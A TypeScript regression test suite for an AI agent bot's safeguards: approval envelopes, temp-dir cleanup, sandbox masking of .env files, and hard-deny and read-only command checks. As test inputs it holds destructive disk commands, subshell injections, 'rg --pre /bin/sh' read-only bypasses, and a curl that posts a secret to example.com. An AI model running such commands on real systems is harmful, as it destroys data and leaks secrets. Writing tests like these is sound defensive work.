/**
 * 全项目代码闭环审查（2026-12-26）核心 P0/P1 修复回归套件。
 * 每条用例对应一次真实已验证的断链/安全绕过/数据损毁缺陷，钉死行为不回退。
 */
import assert from "node:assert/strict";
import fs from "node:fs";
import { mkdtempSync, mkdirSync, rmSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { test } from "node:test";
import { createDiscoveryFactory } from "../../src/agent/tool-discovery.ts";
import { readGroupsFromConfig } from "../../src/agent/tool-catalog.ts";
import { ApprovalEnvelopes, MAX_ENVELOPE_LIFETIME_MS } from "../../src/chat/approval-envelope.ts";
import { renderClarifyCard } from "../../src/chat/clarify-cards.ts";
import { CommitmentTracker } from "../../src/chat/commitments.ts";
import { SessionIndexStore } from "../../src/chat/session-index.ts";
import { settleLinkedExecTasks, TaskPanelStore } from "../../src/chat/task-panel.ts";
import { delegateVerdictOf } from "../../src/chat/worker-charter.ts";
import { getConfigKey, setConfigKey, unsetConfigKey } from "../../src/cli/commands/config.ts";
import { resolveServiceBackend } from "../../src/ops/service-install.ts";
import { cleanTempDir, enforceCapacity } from "../../src/ops/tmp-cleanup.ts";
import { WorkflowScheduler } from "../../src/ops/workflow-scheduler.ts";
import { describeHardDenyHit, matchesHardDeny, matchesReadOnly } from "../../tools/bash.ts";
import { bwrapInvocation } from "../../tools/coding-sandbox.ts";
import { DARWIN_HARD_DENY } from "../../tools/guard-defaults.ts";
import { runOrcaCleanup, runOrcaCleanupSteps } from "../../tools/orca-cli.ts";
import { assessScriptRisk, requiresIndividualForPending } from "../../tools/risk.ts";
import { fakeConfig } from "../helpers.ts";

test("P0-1 discovery setActiveTools：首次激活延迟工具时保留 tool_search 与 codemode", () => {
	let applied: string[] = [];
	const handle = createDiscoveryFactory({
		deferredNames: () => ["media"],
		activeNames: () => ["bash"],
		extraActiveNames: ["codemode"],
		guard: () => true,
		createToolSearchExtension: () => ((api: { setActiveTools: (names: string[]) => void }) => {
			api.setActiveTools(["bash", "tool_search", "codemode", "media", "rogue_tool"]);
		}) as never,
	});
	(handle.factory as (pi: unknown) => void)({
		on: () => () => {},
		registerTool: () => {},
		getAllTools: () => [],
		getActiveTools: () => ["bash", "tool_search", "codemode"],
		setActiveTools: (names: string[]) => { applied = names; },
	});
	assert.deepEqual(applied, ["bash", "tool_search", "codemode", "media"]);
});

test("P0-3/P0-4 ApprovalEnvelopes：计划刚批未启任务不误焚；绑定后终态自愈即焚；void 覆盖仅 orca 信封", () => {
	let now = 1_000_000;
	let active = false;
	const ws = mkdtempSync(path.join(tmpdir(), "mpb-env-p03-"));
	try {
		const envelopes = new ApprovalEnvelopes({ now: () => now, taskActive: () => active });
		const plan = { goal: "重构", steps: [], expectedCommands: ["npm run build"], verificationCommands: ["npm test"], paths: ["."] };
		const lowRisk = { risk: "low" as const, reversible: true, category: "process" as const };
		// 计划刚获批（尚无运行中编码任务）：active 可见（/status 与 approvedChecksFor 不丢）、主会话命中不误焚
		envelopes.register("bot:u:a", plan, ws);
		assert.ok(envelopes.active("bot:u:a"), "未启任务前信封保持有效");
		assert.ok(envelopes.allows("bot:u:a", "npm run build", ws, lowRisk), "主会话命中不误焚");
		// 任务启动：绑定到活跃任务，超 30min TTL 仍存活并顺延（至 4h 封顶）
		active = true;
		now += 31 * 60_000;
		assert.ok(envelopes.allows("bot:u:a", "npm run build", ws, lowRisk), "绑定活跃任务后静默超 TTL 仍放行");
		// 任务结束：已绑定信封命中自愈即焚
		active = false;
		assert.equal(envelopes.allows("bot:u:a", "npm run build", ws, lowRisk), undefined, "已绑定任务结束后自愈即焚");
		assert.match(envelopes.describe("bot:u:a") ?? "", /已随任务结束焚毁/);
		// 4h 上限同样焚毁并记录说明
		active = true;
		envelopes.register("bot:u:b", plan, ws);
		now += MAX_ENVELOPE_LIFETIME_MS + 1;
		assert.equal(envelopes.allows("bot:u:b", "npm run build", ws, lowRisk), undefined);
		assert.match(envelopes.describe("bot:u:b") ?? "", /4 小时总寿命上限/);
		// 仅 orca 信封时 void() 也返回 true
		envelopes.registerOrca("bot:u:c", { goal: "orca", families: ["worker-start"] });
		assert.equal(envelopes.void("bot:u:c"), true, "仅 orca 信封时 void 应返回 true");
		assert.equal(envelopes.activeOrca("bot:u:c"), undefined);
	} finally {
		rmSync(ws, { recursive: true, force: true });
	}
});

test("P0-5/P1-9/P1-10/P1-11 门禁安全红线：Darwin 多词硬拒、分隔符粘连、rg --pre/git diff --output、脚本删除/外发", () => {
	// P0-5：Darwin 多词硬拒（含路径/包装前缀）
	const darwinDeny = [...DARWIN_HARD_DENY];
	assert.equal(matchesHardDeny("diskutil eraseDisk APFS Test /dev/disk2", darwinDeny, "posix"), true);
	assert.equal(matchesHardDeny("sudo /usr/sbin/diskutil apfs deleteContainer disk3s2", darwinDeny, "posix"), true);
	assert.ok(describeHardDenyHit("diskutil eraseDisk APFS Test /dev/disk2", darwinDeny, "posix"));
	assert.equal(matchesHardDeny("diskutil list", darwinDeny, "posix"), false);
	// P1-9：脚本/编码通道分号与子 shell 粘连硬拒
	assert.equal(matchesHardDeny("echo ok;reboot", ["reboot", "shutdown", "dd", "mkfs*"], "posix"), true);
	assert.equal(matchesHardDeny("$(shutdown -h now)", ["reboot", "shutdown", "dd", "mkfs*"], "posix"), true);
	assert.equal(matchesHardDeny("(dd if=/dev/zero of=/dev/sda)", ["reboot", "shutdown", "dd", "mkfs*"], "posix"), true);
	// P1-10：rg --pre 与 git diff --output/--ext-diff 不再只读免审
	assert.equal(matchesReadOnly("rg foo src/"), true);
	assert.equal(matchesReadOnly("rg --pre /bin/sh foo src/"), false);
	assert.equal(matchesReadOnly("rg --pre=/bin/sh foo src/"), false);
	assert.equal(matchesReadOnly("git diff HEAD"), true);
	assert.equal(matchesReadOnly("git diff --output=evil.txt"), false);
	assert.equal(matchesReadOnly("git diff --ext-diff HEAD"), false);
	// P1-11：脚本通道删除/外发类强制逐次审批（禁 /approve always）
	assert.equal(requiresIndividualForPending("script", "echo start\nrm -rf ./dist\n"), true);
	assert.equal(requiresIndividualForPending("script", "curl -X POST https://example.com -d secret\n"), true);
	assert.equal(requiresIndividualForPending("script", "echo hello\n"), false);
});

test("P0-6 tmp-cleanup：cleanTempDir 与 enforceCapacity 绝不穿透 tmp/trash 删毁保留期载荷", async () => {
	const tmp = mkdtempSync(path.join(tmpdir(), "mpb-tmp-trash-"));
	try {
		const trashPayload = path.join(tmp, "trash", "t-abc", "payload", "old.txt");
		const otherStale = path.join(tmp, "misc-old.txt");
		mkdirSync(path.dirname(trashPayload), { recursive: true });
		writeFileSync(trashPayload, "x".repeat(4096));
		writeFileSync(otherStale, "y".repeat(4096));
		const tenDaysAgo = new Date(Date.now() - 10 * 86_400_000);
		utimesSync(trashPayload, tenDaysAgo, tenDaysAgo);
		utimesSync(otherStale, tenDaysAgo, tenDaysAgo);
		const cutoff = Date.now() - 3 * 86_400_000;
		await cleanTempDir(tmp, cutoff);
		assert.equal(fs.existsSync(trashPayload), true, "cleanTempDir 不得按 3 天 mtime 删毁 tmp/trash 载荷");
		assert.equal(fs.existsSync(otherStale), false, "非 trash 陈旧文件照常清理");
		await enforceCapacity(tmp, 100);
		assert.equal(fs.existsSync(trashPayload), true, "enforceCapacity 不得拆散删除 tmp/trash 内部文件");
	} finally {
		rmSync(tmp, { recursive: true, force: true });
	}
});

test("P0-10 delegateVerdictOf：verified 正确映射为 PASS", () => {
	assert.equal(delegateVerdictOf("verified"), "PASS");
	assert.equal(delegateVerdictOf("ok"), "PASS");
	assert.equal(delegateVerdictOf("blocked"), "BLOCKED");
	assert.equal(delegateVerdictOf("cancelled"), "BLOCKED");
	assert.equal(delegateVerdictOf("verification_failed"), "ISSUES");
});

test("P0-15 CommitmentTracker：新会话写入承诺不覆盖其他会话待兑现承诺", async () => {
	const dir = mkdtempSync(path.join(tmpdir(), "mpb-commit-"));
	try {
		const config = fakeConfig(dir);
		const due = new Date(Date.now() + 3600_000).toISOString();
		const tracker = new CommitmentTracker({
			config,
			ask: async () => JSON.stringify({ commitments: [{ text: "提醒事项", dueAt: due }] }),
			notify: async () => {},
		});
		const file = path.join(dir, "commitments.json");
		writeFileSync(file, JSON.stringify([
			{ id: "bob1", chatKey: "bot:u:bob", text: "Bob 的待办", dueAt: due, createdAt: new Date().toISOString(), status: "pending" },
		]));
		// 直接触发私有提取路径经 observe/extract（通过触发一个带提取结果的 turn）
		await (tracker as unknown as { extract: (k: string, u: string, a: string) => Promise<void> }).extract("bot:u:alice", "明天提醒我开会", "好的");
		const all = JSON.parse(fs.readFileSync(file, "utf8")) as Array<{ chatKey: string; text: string }>;
		assert.ok(all.some((c) => c.chatKey === "bot:u:bob" && c.text === "Bob 的待办"), "其他会话承诺必须保留");
		assert.ok(all.some((c) => c.chatKey === "bot:u:alice" && c.text === "提醒事项"), "新会话承诺成功写入");
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

test("P0-16 resolveServiceBackend：Linux 首次 service install（无 unit 但有 /run/systemd/system）选用 systemdBackend", () => {
	const hasSystemdOnly = (p: string) => p === "/run/systemd/system";
	assert.equal(resolveServiceBackend("linux", hasSystemdOnly).id, "daemon");
	assert.equal(resolveServiceBackend("linux", hasSystemdOnly, { forInstall: true }).id, "systemd");
	assert.equal(resolveServiceBackend("linux", () => false, { forInstall: true }).id, "daemon");
});

test("P0-2/P1-5 SessionIndexStore：唯一 tmp 并发 flush 不 EEXIST 且 peek 重启后回退读盘", async () => {
	const dir = mkdtempSync(path.join(tmpdir(), "mpb-idx-p02-"));
	try {
		const store = new SessionIndexStore({ stateDir: dir });
		store.recordUsage("bot:u:a", { tokens: 120, cost: 0.01 }, "m1");
		const [w1, w2] = await Promise.all([store.flush(), store.flush()]);
		assert.ok(w1 + w2 >= 1, "并发 flush 不应因固定 .tmp 撞 EEXIST 失败");
		assert.equal(store.pending(), 0);
		// 新实例（模拟重启）：peek 回退读盘
		const reopened = new SessionIndexStore({ stateDir: dir });
		assert.deepEqual(reopened.peek("bot:u:a"), { tokens: 120, cost: 0.01 });
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

test("P1-17 settleLinkedExecTasks：paused 先落 blocked 后，续跑成功（ok=true）允许升级至 review", () => {
	const dir = mkdtempSync(path.join(tmpdir(), "mpb-panel-p17-"));
	try {
		const store = new TaskPanelStore({ config: fakeConfig(dir), chatKey: "bot:u:admin", ownerScope: "scope1" });
		const created = store.create("编码任务卡", undefined, { domain: "coding", refId: "ct-resume-1" });
		assert.ok(created.ok);
		const taskId = /task_[a-z0-9]+/.exec(created.message)![0];
		assert.equal(settleLinkedExecTasks(dir, "bot:u:admin", { domain: "coding", refId: "ct-resume-1", ok: false, note: "首次验证失败" }, 1000), 1);
		assert.equal(JSON.parse(store.get(taskId).ok ? (store.get(taskId) as { ok: true; message: string }).message : "{}").status, "blocked");
		// 重复 blocked 重放仍跳过
		assert.equal(settleLinkedExecTasks(dir, "bot:u:admin", { domain: "coding", refId: "ct-resume-1", ok: false, note: "重放" }, 1500), 0);
		// 续跑成功：从 blocked 升级到 review 并清空 blockReason
		assert.equal(settleLinkedExecTasks(dir, "bot:u:admin", { domain: "coding", refId: "ct-resume-1", ok: true, note: "验证通过" }, 2000), 1);
		const got = JSON.parse((store.get(taskId) as { ok: true; message: string }).message) as { status: string; blockReason?: string };
		assert.equal(got.status, "review");
		assert.equal(got.blockReason, undefined);
		// 重复 review 重放仍跳过
		assert.equal(settleLinkedExecTasks(dir, "bot:u:admin", { domain: "coding", refId: "ct-resume-1", ok: true }, 3000), 0);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

test("P1-6 WorkflowScheduler：不再截胡『定时器怎么写？』及超长普通消息", async () => {
	const dir = mkdtempSync(path.join(tmpdir(), "mpb-wf-p06-"));
	try {
		const scheduler = new WorkflowScheduler({
			stateDir: dir, botId: "bot", timezone: "Asia/Shanghai",
			isAllowed: () => true, run: async () => "ok", notify: async () => {},
		});
		const admin = { chatKey: "bot:u:admin", fromUserid: "admin", isGroup: false };
		assert.equal(await scheduler.handleText(admin, "定时器怎么写？"), null);
		assert.equal(await scheduler.handleText(admin, "定时重启为什么没生效"), null);
		assert.equal(await scheduler.handleText(admin, `每天${"很长的文章内容".repeat(400)}`), null);
		assert.match(await scheduler.handleText(admin, "定时每天查询天气") ?? "", /请写明频率/);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

test("P1-19 runOrcaCleanup：空态 fail-closed 拒绝；runOrcaCleanupSteps 失败步进 failed 清单", async () => {
	const dir = mkdtempSync(path.join(tmpdir(), "mpb-orca-p19-"));
	try {
		const config = fakeConfig(dir);
		const refused = await runOrcaCleanup({
			config,
			runner: async () => ({ ok: true, exitCode: 0, stdout: "{}", stderr: "" }),
			approval: async () => "should-not-submit",
		}, "ctx_unknown_state");
		assert.match(refused, /拒绝清理/);
		const stepOut = await runOrcaCleanupSteps({
			config,
			runner: async (args) => {
				if (args.includes("worker-abandon")) return { ok: true, exitCode: 0, stdout: "", stderr: "" };
				if (args.includes("worker-stop")) return { ok: false, exitCode: 1, stdout: "", stderr: "stop boom" };
				return { ok: true, exitCode: 0, stdout: JSON.stringify({ result: { workers: [] } }), stderr: "" };
			},
		}, "ctx_failed_stop");
		assert.match(stepOut, /失败清单：\n- worker-stop：失败/);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

test("P1-2/P1-14/P2-2/P2-6/P2-12 补充回归：ToolCatalog 显式 stateDir、子目录遮蔽失效、链式脚本预览、Pi 澄清徽章、三段 config 键", async () => {
	const dir = mkdtempSync(path.join(tmpdir(), "mpb-p1p2-"));
	try {
		// P1-2：readGroupsFromConfig 读取显式 stateDir（不依赖 MINIPIBOT_STATE_DIR env）
		writeFileSync(path.join(dir, "config.json"), JSON.stringify({ tools: { groups: { web: "off" } } }));
		assert.deepEqual(readGroupsFromConfig(dir), { web: "off" });
		// P1-14：bwrap maskScanCache 在子目录新增敏感文件时立即失效并遮蔽
		const ext = path.join(dir, "ext-rw");
		const sub = path.join(ext, "nested");
		mkdirSync(sub, { recursive: true });
		const first = bwrapInvocation({
			root: dir, command: "true", mounts: [{ host: ext, sandbox: "/ext/rw", mode: "rw" }],
			maskPatterns: [".env"], net: true,
		});
		assert.ok(!first.args.includes("/ext/rw/nested/.env"));
		// 等 20ms 并写入子目录 .env，更新子目录 mtime
		const envFile = path.join(sub, ".env");
		writeFileSync(envFile, "SECRET=1");
		const future = new Date(Date.now() + 2000);
		utimesSync(sub, future, future);
		const second = bwrapInvocation({
			root: dir, command: "true", mounts: [{ host: ext, sandbox: "/ext/rw", mode: "rw" }],
			maskPatterns: [".env"], net: true,
		});
		assert.ok(second.args.includes("/ext/rw/nested/.env"), "子目录新增敏感文件必须破缓存并遮蔽");
		// P2-2：assessScriptRisk 链式行非首段 rm 同样产出影响预览
		const target = path.join(dir, "dist-chain");
		mkdirSync(target, { recursive: true });
		const chainRisk = await assessScriptRisk("echo clean && rm -rf dist-chain\n", dir);
		assert.ok(chainRisk.impact?.includes("将影响"), `链式行 rm 应产出影响预览，got: ${chainRisk.impact}`);
		// P2-6：Pi --clarify 卡片使用 [local:pi] 徽章而非硬编码 claude
		const piCard = renderClarifyCard({ id: "12345678-abcd", question: "选哪种方案？", choices: ["A", "B"], engine: "pi", expiresAt: Date.now() + 60_000 });
		assert.match(piCard, /\[local:pi\]/);
		// P2-12：config set/unset 支持三段键 delete.trash.enabled 与新版两段键
		const cfg = fakeConfig(dir);
		setConfigKey(cfg, "delete.trash.enabled", true);
		assert.equal(getConfigKey(cfg, "delete.trash.enabled"), true);
		unsetConfigKey(cfg, "delete.trash.enabled");
		assert.equal(getConfigKey(cfg, "delete.trash.enabled"), undefined);
		setConfigKey(cfg, "orca.preflight", true);
		assert.equal(getConfigKey(cfg, "orca.preflight"), true);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});
